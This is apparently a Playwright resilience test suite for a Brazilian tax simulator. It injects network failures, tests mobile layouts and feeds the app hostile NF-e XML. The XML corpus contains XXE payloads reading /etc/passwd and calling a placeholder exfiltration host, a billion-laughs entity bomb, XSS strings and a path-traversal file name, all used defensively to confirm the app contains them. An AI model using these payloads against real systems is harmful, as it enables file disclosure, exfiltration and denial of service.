/**
 * Chaos / resilience suite for Somi Fiscal (lane: e2e-chaos).
 *
 * Scope: prove the static-artifact floor survives hostile conditions.
 *   1. data + API failure injection (abort, 5xx, corrupt JSON, late offline)
 *   2. hostile NF-e XML via paste and upload (only when that UI is shipped)
 *   3. narrow mobile viewports
 *   4. no uncaught exceptions / console errors under input hammering
 *
 * The suite is selector-agnostic on purpose: it was written before the app
 * shell existed, so it relies on roles, native input types and visible text
 * rather than test ids. Optional surfaces (NF-e is Layer 1 and may be hidden)
 * skip with an explicit reason instead of passing vacuously.
 *
 * Target: Playwright `baseURL` if configured, else PLAYWRIGHT_BASE_URL /
 * BASE_URL, else http://127.0.0.1:3000.
 */
import { expect, test, type Locator, type Page, type Request } from "@playwright/test";

const FALLBACK_BASE_URL =
  process.env.PLAYWRIGHT_BASE_URL ?? process.env.BASE_URL ?? "http://127.0.0.1:3000";

/** Statutory window the simulator must always show (public/data/presets.json `years`). */
const YEAR_IN_WINDOW = /20(2[5-9]|3[0-3])/;

/** Rendering leaks that mean a number or object reached the DOM unformatted. */
const BROKEN_RENDER = /\bNaN\b|\bundefined\b|\[object Object\]|\bInfinity\b/;

/** Next.js crash surfaces (production error boundary and dev overlay). */
const CRASH_SURFACE =
  /Application error: a (client|server)-side exception|Unhandled Runtime Error|Internal Server Error/i;

/** Console noise that is a direct, expected echo of a request we sabotaged. */
const INJECTED_NETWORK_NOISE = /Failed to load resource|net::ERR_|ERR_INTERNET_DISCONNECTED|Failed to fetch|NetworkError/i;

/** Console noise unrelated to app health. */
const BENIGN_CONSOLE = /favicon\.ico|Download the React DevTools/i;

type Watch = {
  pageErrors: string[];
  consoleErrors: string[];
  dialogs: string[];
  requests: Request[];
};

function watch(page: Page): Watch {
  const w: Watch = { pageErrors: [], consoleErrors: [], dialogs: [], requests: [] };
  page.on("pageerror", (err) => w.pageErrors.push(String(err?.stack ?? err)));
  page.on("console", (msg) => {
    if (msg.type() !== "error") return;
    const text = `${msg.text()} ${msg.location().url ?? ""}`;
    if (!BENIGN_CONSOLE.test(text)) w.consoleErrors.push(text);
  });
  page.on("dialog", (dialog) => {
    w.dialogs.push(`${dialog.type()}: ${dialog.message()}`);
    void dialog.dismiss().catch(() => undefined);
  });
  page.on("request", (req) => w.requests.push(req));
  return w;
}

function target(baseURL: string | undefined, path = "/"): string {
  return new URL(path, baseURL ?? FALLBACK_BASE_URL).toString();
}

async function open(page: Page, baseURL: string | undefined, path = "/") {
  const response = await page.goto(target(baseURL, path), { waitUntil: "domcontentloaded" });
  await page.waitForLoadState("load");
  // Give hydration and any client-side data effects a bounded chance to settle.
  await page.waitForLoadState("networkidle", { timeout: 5_000 }).catch(() => undefined);
  return response;
}

async function visibleText(page: Page): Promise<string> {
  return page.evaluate(() => document.body?.innerText ?? "");
}

/** The simulator floor: real content, a statutory year, no crash surface, no raw NaN. */
async function expectHealthyFloor(page: Page, label: string) {
  await expect
    .poll(async () => (await visibleText(page)).trim().length, {
      message: `${label}: page rendered almost no text`,
      timeout: 10_000,
    })
    .toBeGreaterThan(200);
  const text = await visibleText(page);
  expect(text, `${label}: no 2025-2033 year visible, simulator floor is gone`).toMatch(YEAR_IN_WINDOW);
  expect(text, `${label}: crash surface is visible`).not.toMatch(CRASH_SURFACE);
  expect(text, `${label}: unformatted value leaked into the UI`).not.toMatch(BROKEN_RENDER);
}

function expectNoUncaught(w: Watch, label: string) {
  expect(w.pageErrors, `${label}: uncaught exception / unhandled rejection`).toEqual([]);
}

function expectCleanConsole(w: Watch, label: string, opts: { allowInjectedNoise?: boolean } = {}) {
  const errors = opts.allowInjectedNoise
    ? w.consoleErrors.filter((e) => !INJECTED_NETWORK_NOISE.test(e))
    : w.consoleErrors;
  expect(errors, `${label}: console.error output`).toEqual([]);
}

/** Drive every slider, select and radio the page exposes; returns how many controls moved. */
async function hammerControls(page: Page): Promise<number> {
  let touched = 0;

  const sliders = page.locator('input[type="range"]:visible, [role="slider"]:visible');
  for (let i = 0; i < Math.min(await sliders.count(), 4); i++) {
    const slider = sliders.nth(i);
    if (!(await slider.isEnabled().catch(() => false))) continue;
    await slider.focus();
    for (const key of ["Home", "End", "Home", ...Array(12).fill("ArrowRight"), ...Array(5).fill("ArrowLeft"), "End"]) {
      await page.keyboard.press(key as string);
    }
    touched++;
  }

  const selects = page.locator("select:visible");
  for (let i = 0; i < Math.min(await selects.count(), 4); i++) {
    const select = selects.nth(i);
    if (!(await select.isEnabled().catch(() => false))) continue;
    const values = await select.locator("option").evaluateAll((opts) =>
      opts.filter((o) => !(o as HTMLOptionElement).disabled).map((o) => (o as HTMLOptionElement).value),
    );
    for (const value of values.slice(0, 12)) await select.selectOption(value);
    touched++;
  }

  const toggles = page.locator(
    'input[type="radio"]:visible, [role="radio"]:visible, [role="tab"]:visible, button[aria-pressed]:visible',
  );
  for (let i = 0; i < Math.min(await toggles.count(), 16); i++) {
    const toggle = toggles.nth(i);
    if (!(await toggle.isEnabled().catch(() => false))) continue;
    await toggle.click({ timeout: 750, force: true }).catch(() => undefined);
    touched++;
  }
  // Land back on the first toggle so a tab sweep does not leave the simulator hidden.
  if ((await toggles.count()) > 0) await toggles.first().click({ timeout: 750, force: true }).catch(() => undefined);

  return touched;
}

// ---------------------------------------------------------------------------
// 1. Baseline hygiene
// ---------------------------------------------------------------------------

test.describe("chaos: baseline hygiene", () => {
  test("cold load has no uncaught errors, console errors or failed same-origin requests", async ({ page, baseURL }) => {
    const w = watch(page);
    const failed: string[] = [];
    const origin = new URL(target(baseURL)).origin;
    page.on("requestfailed", (req) => {
      if (req.url().startsWith(origin)) failed.push(`${req.method()} ${req.url()} ${req.failure()?.errorText ?? ""}`);
    });
    page.on("response", (res) => {
      if (res.url().startsWith(origin) && res.status() >= 500) failed.push(`${res.status()} ${res.url()}`);
    });

    const response = await open(page, baseURL);
    expect(response?.status(), "home must answer 2xx with zero login").toBeLessThan(300);
    expect(new URL(page.url()).pathname, "home must not redirect to a login wall").not.toMatch(/login|signin|auth/i);

    await expectHealthyFloor(page, "cold load");
    expectNoUncaught(w, "cold load");
    expectCleanConsole(w, "cold load");
    expect(failed, "same-origin requests failed on a healthy network").toEqual([]);
  });

  test("hostile query string and hash do not break rendering", async ({ page, baseURL }) => {
    const w = watch(page);
    await open(
      page,
      baseURL,
      "/?preset=__does_not_exist__&year=1999&ano=99999&as_of=not-a-date&valor=-1e309&x=%3Cscript%3Ealert(1)%3C/script%3E#%00%F0%9F%92%A5",
    );
    await expectHealthyFloor(page, "hostile URL");
    expectNoUncaught(w, "hostile URL");
    expectCleanConsole(w, "hostile URL");
    expect(w.dialogs, "query string was executed as script").toEqual([]);
  });

  test("unknown route degrades to a 404, not a 5xx or crash", async ({ page, baseURL }) => {
    const w = watch(page);
    const response = await open(page, baseURL, "/__chaos__/definitely-not-a-route");
    expect(response?.status() ?? 0, "unknown route must not be a server error").toBeLessThan(500);
    expect(await visibleText(page)).not.toMatch(CRASH_SURFACE);
    expectNoUncaught(w, "unknown route");
  });
});

// ---------------------------------------------------------------------------
// 2. Data / API failure injection
// ---------------------------------------------------------------------------

type Sabotage = { name: string; apply: (page: Page, appOrigin: string) => Promise<unknown> };

const DATA_GLOB = "**/data/*.json*";
const API_GLOB = "**/api/**";

const SABOTAGES: Sabotage[] = [
  {
    name: "static data requests are aborted",
    apply: (page) => page.route(DATA_GLOB, (route) => route.abort("connectionrefused")),
  },
  {
    name: "static data requests return 503",
    apply: (page) => page.route(DATA_GLOB, (route) => route.fulfill({ status: 503, body: "upstream unavailable" })),
  },
  {
    name: "static data requests return corrupt JSON with 200",
    apply: (page) =>
      page.route(DATA_GLOB, (route) =>
        route.fulfill({ status: 200, contentType: "application/json", body: '{"presets":[{"rows":' }),
      ),
  },
  {
    name: "static data requests return valid JSON of the wrong shape",
    apply: (page) =>
      page.route(DATA_GLOB, (route) =>
        route.fulfill({ status: 200, contentType: "application/json", body: '{"presets":null,"years":"x","runs":{}}' }),
      ),
  },
  {
    name: "every /api call is aborted (oracle and live duel down)",
    apply: (page) => page.route(API_GLOB, (route) => route.abort("failed")),
  },
  {
    name: "every /api call returns 500 with an HTML body",
    apply: (page) =>
      page.route(API_GLOB, (route) =>
        route.fulfill({ status: 500, contentType: "text/html", body: "<html><body>boom</body></html>" }),
      ),
  },
  {
    name: "every /api call hangs past any reasonable timeout",
    apply: (page) => page.route(API_GLOB, () => undefined /* never settled */),
  },
  {
    name: "all third-party origins are unreachable",
    apply: (page, appOrigin) =>
      page.route(
        (url) => /^https?:$/.test(url.protocol) && url.origin !== appOrigin,
        (route) => route.abort("internetdisconnected"),
      ),
  },
];

test.describe("chaos: data and API failure fallback", () => {
  for (const sabotage of SABOTAGES) {
    test(`simulator floor survives when ${sabotage.name}`, async ({ page, baseURL }) => {
      const w = watch(page);
      await sabotage.apply(page, new URL(target(baseURL)).origin);
      await open(page, baseURL);

      await expectHealthyFloor(page, sabotage.name);
      const touched = await hammerControls(page);
      test.info().annotations.push({ type: "controls-hammered", description: String(touched) });
      await expectHealthyFloor(page, `${sabotage.name} (after interaction)`);

      expectNoUncaught(w, sabotage.name);
      expectCleanConsole(w, sabotage.name, { allowInjectedNoise: true });
    });
  }

  test("network dropped after load: presets and years keep working from the bundled artifacts", async ({
    page,
    context,
    baseURL,
  }) => {
    const w = watch(page);
    await open(page, baseURL);
    await expectHealthyFloor(page, "before offline");
    const before = await visibleText(page);

    await context.setOffline(true);
    try {
      const touched = await hammerControls(page);
      test.info().annotations.push({ type: "controls-hammered", description: String(touched) });
      await expectHealthyFloor(page, "offline after load");

      if (touched > 0) {
        // Controls ended on a different state than the default; the view should have reacted
        // without the network. Soft: a page whose last control state equals the default is legal.
        expect.soft(await visibleText(page), "offline interaction changed nothing on screen").not.toEqual(before);
      }
    } finally {
      await context.setOffline(false);
    }

    expectNoUncaught(w, "offline after load");
    expectCleanConsole(w, "offline after load", { allowInjectedNoise: true });
  });

  test("failure states never invent numbers: degraded page shows no more BRL figures than the healthy page", async ({
    browser,
    baseURL,
  }) => {
    const countMoney = async (sabotaged: boolean) => {
      const context = await browser.newContext();
      const page = await context.newPage();
      if (sabotaged) {
        await page.route(DATA_GLOB, (route) => route.abort("failed"));
        await page.route(API_GLOB, (route) => route.abort("failed"));
      }
      await open(page, baseURL);
      const text = await visibleText(page);
      await context.close();
      return new Set(text.match(/R\$\s?[\d.]+,\d{2}/g) ?? []);
    };

    const healthy = await countMoney(false);
    const degraded = await countMoney(true);
    const invented = [...degraded].filter((amount) => !healthy.has(amount));
    expect(invented, "amounts appeared only when data sources were down").toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// 3. Hostile NF-e XML (paste + upload) — runs only if the UI is shipped
// ---------------------------------------------------------------------------

/** Expanded only by a parser that honours internal DTD entities; never present literally in the payload. */
const ENTITY_CANARY = "SOMI_ENTITY_CANARY";
/** Present literally in every payload so we can spot raw XML leaving the browser. */
const RAW_MARKER = "somi-chaos-raw-xml-marker-7f3a";
const EXFIL_HOST = "xxe-canary.invalid";

const XML_CORPUS: { name: string; body: string }[] = [
  { name: "empty", body: "" },
  { name: "whitespace only", body: " \n\t " },
  { name: "not XML at all", body: `isto não é um XML ${RAW_MARKER} {"json": true}` },
  { name: "truncated NF-e", body: `<?xml version="1.0" encoding="UTF-8"?><nfeProc><NFe><infNFe Id="${RAW_MARKER}"><det nItem="1"><prod><vProd>100.0` },
  { name: "mismatched tags", body: `<NFe><infNFe><det></infNFe></det><x>${RAW_MARKER}</NFe>` },
  { name: "well-formed but wrong root", body: `<?xml version="1.0"?><rss><channel><title>${RAW_MARKER}</title></channel></rss>` },
  {
    name: "NF-e with non-numeric and absurd amounts",
    body: `<?xml version="1.0"?><NFe xmlns="http://www.portalfiscal.inf.br/nfe"><infNFe Id="${RAW_MARKER}"><det nItem="1"><prod><NCM>0</NCM><vProd>abc</vProd><qCom>-1e999</qCom><vUnCom>NaN</vUnCom></prod></det><total><ICMSTot><vNF>99999999999999999999999999.999</vNF></ICMSTot></total></infNFe></NFe>`,
  },
  {
    name: "XXE external file entity",
    body: `<?xml version="1.0"?><!DOCTYPE NFe [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><NFe><infNFe Id="${RAW_MARKER}"><emit><xNome>&xxe;</xNome></emit></infNFe></NFe>`,
  },
  {
    name: "XXE external HTTP entity and parameter entity",
    body: `<?xml version="1.0"?><!DOCTYPE NFe [<!ENTITY % remote SYSTEM "http://${EXFIL_HOST}/evil.dtd">%remote;<!ENTITY ext SYSTEM "http://${EXFIL_HOST}/leak">]><NFe><infNFe Id="${RAW_MARKER}"><emit><xNome>&ext;</xNome></emit></infNFe></NFe>`,
  },
  {
    name: "internal entity expansion",
    body: `<?xml version="1.0"?><!DOCTYPE NFe [<!ENTITY a "SOMI_ENTITY"><!ENTITY b "&a;_CANARY">]><NFe><infNFe Id="${RAW_MARKER}"><emit><xNome>&b;</xNome></emit><dest><xNome>&b;</xNome></dest></infNFe></NFe>`,
  },
  {
    name: "billion laughs",
    body: `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">${Array.from({ length: 9 }, (_, i) => `<!ENTITY lol${i + 1} "${`&lol${i === 0 ? "" : i};`.repeat(10)}">`).join("")}]><NFe><infNFe Id="${RAW_MARKER}"><emit><xNome>&lol9;</xNome></emit></infNFe></NFe>`,
  },
  {
    name: "script and event-handler injection in text fields",
    body: `<?xml version="1.0"?><NFe xmlns="http://www.portalfiscal.inf.br/nfe"><infNFe Id="${RAW_MARKER}"><emit><CNPJ>99000000000191</CNPJ><xNome><![CDATA[<img src=x onerror="alert('xss-cdata')"><script>alert('xss-script')</script>]]></xNome></emit><det nItem="1"><prod><xProd>&lt;svg onload=alert('xss-svg')&gt;</xProd><vProd>10.00</vProd></prod></det></infNFe></NFe>`,
  },
  { name: "binary garbage", body: `\u0000\u0001\u0002\uFFFE\uFFFF<NFe>${RAW_MARKER}\u0000</NFe>` },
  { name: "deeply nested", body: `${"<a>".repeat(20_000)}${RAW_MARKER}${"</a>".repeat(20_000)}` },
];

type XmlSurface = { textarea: Locator | null; fileInput: Locator | null };

async function findXmlSurface(page: Page): Promise<XmlSurface> {
  const probe = async (): Promise<XmlSurface> => {
    const fileInput = page.locator('input[type="file"]');
    const textarea = page.locator("textarea:visible");
    return {
      fileInput: (await fileInput.count()) > 0 ? fileInput.first() : null,
      textarea: (await textarea.count()) > 0 ? textarea.first() : null,
    };
  };

  let surface = await probe();
  if (surface.fileInput || surface.textarea) return surface;

  // The NF-e surface may sit behind a tab, disclosure or nav link.
  const openers = page
    .locator('[role="tab"], button, summary, a[href^="#"], a[href^="/"]')
    .filter({ hasText: /NF-?e|XML|nota fiscal/i });
  for (let i = 0; i < Math.min(await openers.count(), 4); i++) {
    const opener = openers.nth(i);
    if (!(await opener.isVisible().catch(() => false))) continue;
    await opener.click({ timeout: 2_000 }).catch(() => undefined);
    await page.waitForLoadState("domcontentloaded").catch(() => undefined);
    surface = await probe();
    if (surface.fileInput || surface.textarea) return surface;
  }
  return surface;
}

async function submitXmlIfNeeded(page: Page) {
  const submit = page
    .getByRole("button", { name: /analisar|processar|importar|validar|ler |ler$|carregar|enviar|simular|parse|import|load/i })
    .first();
  if ((await submit.count()) > 0 && (await submit.isVisible().catch(() => false)) && (await submit.isEnabled().catch(() => false))) {
    await submit.click({ timeout: 2_000 }).catch(() => undefined);
  }
}

/** Raw XML must not leave the browser, XXE must not resolve, injected markup must not execute. */
async function expectXmlContained(page: Page, w: Watch, label: string, requestsBefore: number) {
  // The main thread must still answer: an entity bomb or deep nesting would hang it.
  await expect
    .poll(() => page.evaluate(() => 1 + 1).catch(() => 0), { message: `${label}: page stopped responding`, timeout: 10_000 })
    .toBe(2);

  const text = await visibleText(page);
  expect(text, `${label}: crash surface`).not.toMatch(CRASH_SURFACE);
  expect(text, `${label}: internal DTD entity was expanded`).not.toContain(ENTITY_CANARY);
  expect(text, `${label}: local file content was read through XXE`).not.toMatch(/root:.*:0:0:/);
  expect(text, `${label}: unformatted value leaked into the UI`).not.toMatch(BROKEN_RENDER);
  expect(text, `${label}: simulator floor disappeared after bad XML`).toMatch(YEAR_IN_WINDOW);

  expect(w.dialogs, `${label}: injected script executed`).toEqual([]);
  expect(
    await page.locator('img[src="x"], svg[onload], [onerror]').count(),
    `${label}: XML text was inserted as live HTML`,
  ).toBe(0);
  expectNoUncaught(w, label);

  const sent = w.requests.slice(requestsBefore);
  const leaked = sent.filter((req) => {
    const url = req.url();
    return (
      url.includes(EXFIL_HOST) ||
      url.startsWith("file:") ||
      url.includes(RAW_MARKER) ||
      (req.postData() ?? "").includes(RAW_MARKER)
    );
  });
  expect(
    leaked.map((req) => `${req.method()} ${req.url()}`),
    `${label}: raw XML or an external entity left the browser`,
  ).toEqual([]);
}

test.describe("chaos: hostile NF-e XML", () => {
  test("pasted malformed and malicious XML is rejected without crash, expansion or exfiltration", async ({
    page,
    baseURL,
  }) => {
    test.slow();
    const w = watch(page);
    await page.route(`**://${EXFIL_HOST}/**`, (route) => route.abort("blockedbyclient"));
    await open(page, baseURL);
    const { textarea } = await findXmlSurface(page);
    test.skip(!textarea, "No visible textarea: NF-e paste UI is not shipped (Layer 1 may be hidden).");

    for (const sample of XML_CORPUS) {
      const before = w.requests.length;
      await textarea!.fill(sample.body, { timeout: 15_000 });
      await textarea!.blur().catch(() => undefined);
      await submitXmlIfNeeded(page);
      await page.waitForTimeout(250);
      await expectXmlContained(page, w, `paste / ${sample.name}`, before);
    }
    expectCleanConsole(w, "paste corpus", { allowInjectedNoise: true });
  });

  test("uploaded malformed, malicious, mistyped and oversized files are rejected safely", async ({ page, baseURL }) => {
    test.slow();
    const w = watch(page);
    await page.route(`**://${EXFIL_HOST}/**`, (route) => route.abort("blockedbyclient"));
    await open(page, baseURL);
    const { fileInput } = await findXmlSurface(page);
    test.skip(!fileInput, "No file input: NF-e upload UI is not shipped (Layer 1 may be hidden).");

    const files = [
      ...XML_CORPUS.map((sample, i) => ({
        label: sample.name,
        name: `chaos-${i}.xml`,
        mimeType: "text/xml",
        buffer: Buffer.from(sample.body, "utf8"),
      })),
      {
        label: "PNG renamed to .xml",
        name: "nota.xml",
        mimeType: "text/xml",
        buffer: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]),
      },
      {
        label: "UTF-16 with BOM",
        name: "utf16.xml",
        mimeType: "text/xml",
        buffer: Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(`<NFe>${RAW_MARKER}</NFe>`, "utf16le")]),
      },
      {
        label: "8 MB oversized file",
        name: "oversized.xml",
        mimeType: "text/xml",
        buffer: Buffer.concat([
          Buffer.from(`<?xml version="1.0"?><NFe><infNFe Id="${RAW_MARKER}"><infCpl>`),
          Buffer.alloc(8 * 1024 * 1024, "A"),
          Buffer.from("</infCpl></infNFe></NFe>"),
        ]),
      },
      {
        label: "path-traversal and markup in file name",
        name: `..%2F..%2F<img src=x onerror=alert(1)>.xml`,
        mimeType: "text/xml",
        buffer: Buffer.from(`<NFe>${RAW_MARKER}</NFe>`),
      },
    ];

    for (const file of files) {
      const before = w.requests.length;
      await fileInput!.setInputFiles({ name: file.name, mimeType: file.mimeType, buffer: file.buffer });
      await submitXmlIfNeeded(page);
      await page.waitForTimeout(250);
      await expectXmlContained(page, w, `upload / ${file.label}`, before);
    }
    expectCleanConsole(w, "upload corpus", { allowInjectedNoise: true });
  });
});

// ---------------------------------------------------------------------------
// 4. Mobile viewports
// ---------------------------------------------------------------------------

const MOBILE_VIEWPORTS = [
  { name: "320x568 (smallest supported phone)", width: 320, height: 568 },
  { name: "390x844 (current mainstream phone)", width: 390, height: 844 },
  { name: "844x390 (phone landscape)", width: 844, height: 390 },
];

test.describe("chaos: mobile viewport", () => {
  for (const viewport of MOBILE_VIEWPORTS) {
    test.describe(viewport.name, () => {
      test.use({ viewport: { width: viewport.width, height: viewport.height }, hasTouch: true });

      test("renders the simulator floor without page-level horizontal overflow or errors", async ({ page, baseURL }) => {
        const w = watch(page);
        await open(page, baseURL);
        await expectHealthyFloor(page, viewport.name);

        const overflow = await page.evaluate(() => {
          const doc = document.documentElement;
          const offenders: string[] = [];
          if (doc.scrollWidth > doc.clientWidth + 1) {
            for (const el of Array.from(document.body.querySelectorAll<HTMLElement>("*"))) {
              const rect = el.getBoundingClientRect();
              if (rect.width > 0 && rect.right > doc.clientWidth + 1) {
                // An element inside its own horizontal scroller is fine; only report page-level spill.
                let parent = el.parentElement;
                let contained = false;
                while (parent && parent !== document.body) {
                  const ox = getComputedStyle(parent).overflowX;
                  if (ox === "auto" || ox === "scroll" || ox === "hidden" || ox === "clip") {
                    contained = true;
                    break;
                  }
                  parent = parent.parentElement;
                }
                if (!contained) {
                  offenders.push(`${el.tagName.toLowerCase()}.${String(el.className).slice(0, 60)} right=${Math.round(rect.right)}`);
                  if (offenders.length >= 5) break;
                }
              }
            }
          }
          return { scrollWidth: doc.scrollWidth, clientWidth: doc.clientWidth, offenders };
        });
        expect(
          overflow.scrollWidth,
          `page scrolls horizontally at ${viewport.width}px; first offenders: ${overflow.offenders.join(" | ") || "n/a"}`,
        ).toBeLessThanOrEqual(overflow.clientWidth + 1);

        expectNoUncaught(w, viewport.name);
        expectCleanConsole(w, viewport.name);
      });

      test("primary controls stay reachable and operable", async ({ page, baseURL }) => {
        const w = watch(page);
        await open(page, baseURL);

        const controls = page.locator(
          'input[type="range"]:visible, [role="slider"]:visible, select:visible, [role="tab"]:visible, [role="radio"]:visible, button:visible',
        );
        const count = await controls.count();
        expect(count, "no interactive control is visible on mobile").toBeGreaterThan(0);

        const offscreen: string[] = [];
        for (let i = 0; i < Math.min(count, 25); i++) {
          const control = controls.nth(i);
          await control.scrollIntoViewIfNeeded().catch(() => undefined);
          const box = await control.boundingBox();
          if (!box) continue;
          if (box.x < -1 || box.x + box.width > viewport.width + 1) {
            const name = (await control.getAttribute("aria-label")) ?? (await control.innerText().catch(() => "")).slice(0, 40);
            offscreen.push(`${name || "(unnamed)"} x=${Math.round(box.x)} w=${Math.round(box.width)}`);
          }
        }
        expect(offscreen, "controls are clipped outside the viewport").toEqual([]);

        const touched = await hammerControls(page);
        test.info().annotations.push({ type: "controls-hammered", description: String(touched) });
        await expectHealthyFloor(page, `${viewport.name} after interaction`);
        expectNoUncaught(w, `${viewport.name} interaction`);
        expectCleanConsole(w, `${viewport.name} interaction`);
      });
    });
  }
});

// ---------------------------------------------------------------------------
// 5. Interaction storms
// ---------------------------------------------------------------------------

test.describe("chaos: interaction storms", () => {
  test("sweeping every year, preset and toggle repeatedly never throws or renders NaN", async ({ page, baseURL }) => {
    const w = watch(page);
    await open(page, baseURL);

    let touched = 0;
    for (let round = 0; round < 3; round++) {
      touched += await hammerControls(page);
      expect(await visibleText(page), `round ${round}: unformatted value`).not.toMatch(BROKEN_RENDER);
    }
    expect(touched, "found no slider, select, radio or tab to drive: the simulator is not interactive").toBeGreaterThan(0);

    await expectHealthyFloor(page, "interaction storm");
    expectNoUncaught(w, "interaction storm");
    expectCleanConsole(w, "interaction storm");
  });

  test("garbage typed into every free-form field is contained", async ({ page, baseURL }) => {
    const w = watch(page);
    await open(page, baseURL);

    const fields = page.locator(
      'input[type="text"]:visible, input[type="number"]:visible, input[type="search"]:visible, input:not([type]):visible',
    );
    const count = await fields.count();
    test.skip(count === 0, "No free-form input on the page (preset-driven UI).");

    const garbage = ["-1", "0", "1e309", "999999999999999999999999", "1.234.567,899", "abc", "<img src=x onerror=alert(1)>", "  ", "١٢٣"];
    for (let i = 0; i < Math.min(count, 8); i++) {
      const field = fields.nth(i);
      if (!(await field.isEditable().catch(() => false))) continue;
      const isNumber = (await field.getAttribute("type")) === "number";
      for (const value of garbage) {
        // Native number inputs refuse non-numeric fill(); type the keys instead.
        if (isNumber) {
          await field.fill("");
          await field.pressSequentially(value, { delay: 0 }).catch(() => undefined);
        } else {
          await field.fill(value);
        }
        await field.blur().catch(() => undefined);
        const text = await visibleText(page);
        expect(text, `field ${i} <- ${JSON.stringify(value)}: unformatted value`).not.toMatch(BROKEN_RENDER);
        expect(text, `field ${i} <- ${JSON.stringify(value)}: crash surface`).not.toMatch(CRASH_SURFACE);
      }
    }

    expect(w.dialogs, "typed markup executed").toEqual([]);
    expectNoUncaught(w, "garbage input");
    expectCleanConsole(w, "garbage input");
  });

  test("reload and back/forward mid-interaction recover cleanly", async ({ page, baseURL }) => {
    const w = watch(page);
    await open(page, baseURL);
    await hammerControls(page);
    await page.reload({ waitUntil: "load" });
    await expectHealthyFloor(page, "after reload");
    await open(page, baseURL, "/__chaos__/missing");
    await page.goBack({ waitUntil: "load" });
    await expectHealthyFloor(page, "after back navigation");
    expectNoUncaught(w, "reload / history");
  });
});
